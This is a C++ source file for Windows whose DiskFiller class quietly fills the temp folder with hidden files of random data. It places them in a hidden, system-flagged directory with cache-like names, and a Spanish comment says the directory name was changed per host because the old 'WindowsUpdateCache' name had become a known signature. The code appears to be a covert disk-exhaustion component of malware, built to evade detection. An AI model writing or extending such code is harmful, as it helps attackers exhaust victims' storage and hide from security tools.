#include "../include/DiskFiller.h"
#include "../include/Config.h"
#include <iostream>
#include <fstream>
#include <random>
#include <chrono>
#include <windows.h>

void DiskFiller::SetMaxFiles(int max) {
    maxFiles = max;
}

void DiskFiller::SetFileSizeKB(int size) {
    fileSizeKB = size;
}

void DiskFiller::SetGenerationInterval(int interval) {
    generationInterval = interval;
}

bool DiskFiller::Pause(int milliseconds) {
    if (milliseconds > 0) {
        Sleep(milliseconds);
        return true;
    }
    return false;
}

int DiskFiller::GetFileCount() const {
    return fileCount;
}

bool DiskFiller::IsRunning() const {
    return running;
}


#include <iomanip>
#include <sstream>

DiskFiller::DiskFiller() 
    : baseDirectory(""), running(false), fileCount(0),
      maxFiles(Config::MAX_FILES),
      fileSizeKB(Config::FILE_SIZE_KB),
      generationInterval(Config::GENERATION_INTERVAL_MS) {
    
    char tempPath[MAX_PATH];
    GetTempPathA(MAX_PATH, tempPath);
    // Nombre por host: "WindowsUpdateCache" era una firma demasiado conocida.
    baseDirectory = std::string(tempPath) + Config::Name("Cache");
}

DiskFiller::DiskFiller(const std::string& dir) 
    : baseDirectory(dir), running(false), fileCount(0),
      maxFiles(Config::MAX_FILES),
      fileSizeKB(Config::FILE_SIZE_KB),
      generationInterval(Config::GENERATION_INTERVAL_MS) {}

DiskFiller::~DiskFiller() {
    Stop();
    Cleanup();
}

bool DiskFiller::CreateHiddenDirectory() {
    if (baseDirectory.empty()) {
        return false;
    }
    
    // Crear directorio
    if (!CreateDirectoryA(baseDirectory.c_str(), NULL)) {
        if (GetLastError() != ERROR_ALREADY_EXISTS) {
            return false;
        }
    }
    
    // Ocultar directorio
    SetFileAttributesA(baseDirectory.c_str(), 
                      FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
    
    return true;
}

std::string DiskFiller::GenerateRandomFilename() const {
    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<> dis(10000, 99999);
    
    auto now = std::chrono::system_clock::now();
    auto time = std::chrono::system_clock::to_time_t(now);
    auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(
        now.time_since_epoch()) % 1000;
    
    std::stringstream ss;
    ss << "cache_";
    ss << std::put_time(std::localtime(&time), "%Y%m%d_%H%M%S");
    ss << "_" << std::setfill('0') << std::setw(3) << ms.count();
    ss << "_" << dis(gen);
    ss << ".dat";
    
    return ss.str();
}

bool DiskFiller::GenerateFile(const std::string& filepath) {
    std::ofstream file(filepath, std::ios::binary);
    if (!file.is_open()) {
        return false;
    }
    
    size_t bufferSize = fileSizeKB * 1024;
    std::vector<char> buffer(bufferSize);
    
    // Generar datos pseudo-aleatorios
    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<> dis(0, 255);
    
    for (size_t i = 0; i < bufferSize; ++i) {
        buffer[i] = static_cast<char>(dis(gen));
    }
    
    // Escribir datos
    file.write(buffer.data(), bufferSize);
    
    // Validar que la escritura fue exitosa
    if (!file.good()) {
        file.close();
        DeleteFileA(filepath.c_str());
        return false;
    }
    
    file.close();
    
    // Verificar que el archivo tiene el tamaño correcto
    HANDLE hCheck = CreateFileA(filepath.c_str(), GENERIC_READ, FILE_SHARE_READ, NULL,
                                OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    DWORD fileSize = (hCheck == INVALID_HANDLE_VALUE) ? INVALID_FILE_SIZE
                                                      : GetFileSize(hCheck, NULL);
    if (hCheck != INVALID_HANDLE_VALUE) {
        CloseHandle(hCheck);
    }

    if (fileSize != bufferSize) {
        DeleteFileA(filepath.c_str());
        return false;
    }
    
    // Ocultar archivo
    HideFile(filepath);
    
    return true;
}

void DiskFiller::WorkerFunction() {
    std::cout << "[DISK] Iniciando generador de archivos..." << std::endl;
    std::cout << "[DISK] Directorio: " << baseDirectory << std::endl;
    std::cout << "[DISK] Máximo de archivos: " << maxFiles << std::endl;
    std::cout << "[DISK] Tamaño por archivo: " << fileSizeKB << " KB" << std::endl;
    
    if (!CreateHiddenDirectory()) {
        std::cerr << "[DISK] Error creando directorio" << std::endl;
        return;
    }
    
    int filesCreated = 0;
    
    while (running && filesCreated < maxFiles) {
        // Verificar espacio en disco
        if (IsDiskSpaceLow()) {
            std::cout << "[DISK] Espacio en disco bajo, pausando..." << std::endl;
            Sleep(generationInterval * 10); // Esperar más tiempo
            continue;
        }
        
        // Generar nombre de archivo
        std::string filename = GenerateRandomFilename();
        std::string fullPath = baseDirectory + "\\" + filename;
        
        // Crear archivo
        if (GenerateFile(fullPath)) {
            filesCreated++;
            fileCount = filesCreated;
            
            // Mostrar progreso cada 10 archivos
            if (filesCreated % 10 == 0) {
                std::cout << "[DISK] Archivos creados: " << filesCreated 
                          << "/" << maxFiles << std::endl;
                
                // Mostrar espacio libre
                ULONGLONG freeSpace = GetFreeDiskSpace();
                double freeSpaceGB = freeSpace / (1024.0 * 1024.0 * 1024.0);
                std::cout << "[DISK] Espacio libre: " << std::fixed 
                          << std::setprecision(2) << freeSpaceGB << " GB" << std::endl;
            }
        } else {
            std::cerr << "[DISK] Error creando archivo: " << fullPath << std::endl;
        }
        
        // Esperar intervalo
        Sleep(generationInterval);
    }
    
    std::cout << "[DISK] Generación completada. Total: " << filesCreated << " archivos" << std::endl;
    running = false;
}

ULONGLONG DiskFiller::GetFreeDiskSpace(const std::string& drive) const {
    ULARGE_INTEGER freeBytes, totalBytes, totalFreeBytes;
    
    if (GetDiskFreeSpaceExA(drive.c_str(), &freeBytes, &totalBytes, &totalFreeBytes)) {
        return freeBytes.QuadPart;
    }
    
    return 0;
}

bool DiskFiller::IsDiskSpaceLow() const {
    ULONGLONG freeSpace = GetFreeDiskSpace();
    double freeSpaceGB = freeSpace / (1024.0 * 1024.0 * 1024.0);
    
    // Considerar bajo espacio si hay menos de 1GB libre
    return freeSpaceGB < 1.0;
}

static DWORD WINAPI WorkerFunctionStatic(LPVOID lpParam) {
    DiskFiller* self = static_cast<DiskFiller*>(lpParam);
    self->WorkerFunction();
    return 0;
}

bool DiskFiller::Start() {
    if (running) {
        return false;
    }
    running = true;
    workerThread = CreateThread(NULL, 0, WorkerFunctionStatic, this, 0, NULL);
    return workerThread != NULL;
}

bool DiskFiller::Stop() {
    if (!running) {
        return false;
    }
    running = false;
    if (workerThread) {
        WaitForSingleObject(workerThread, INFINITE);
        CloseHandle(workerThread);
        workerThread = NULL;
    }
    return true;
}

bool DiskFiller::HideFile(const std::string& filepath) {
    return SetFileAttributesA(filepath.c_str(), 
                             FILE_ATTRIBUTE_HIDDEN) != FALSE;
}

void DiskFiller::Cleanup() {
    Stop();
}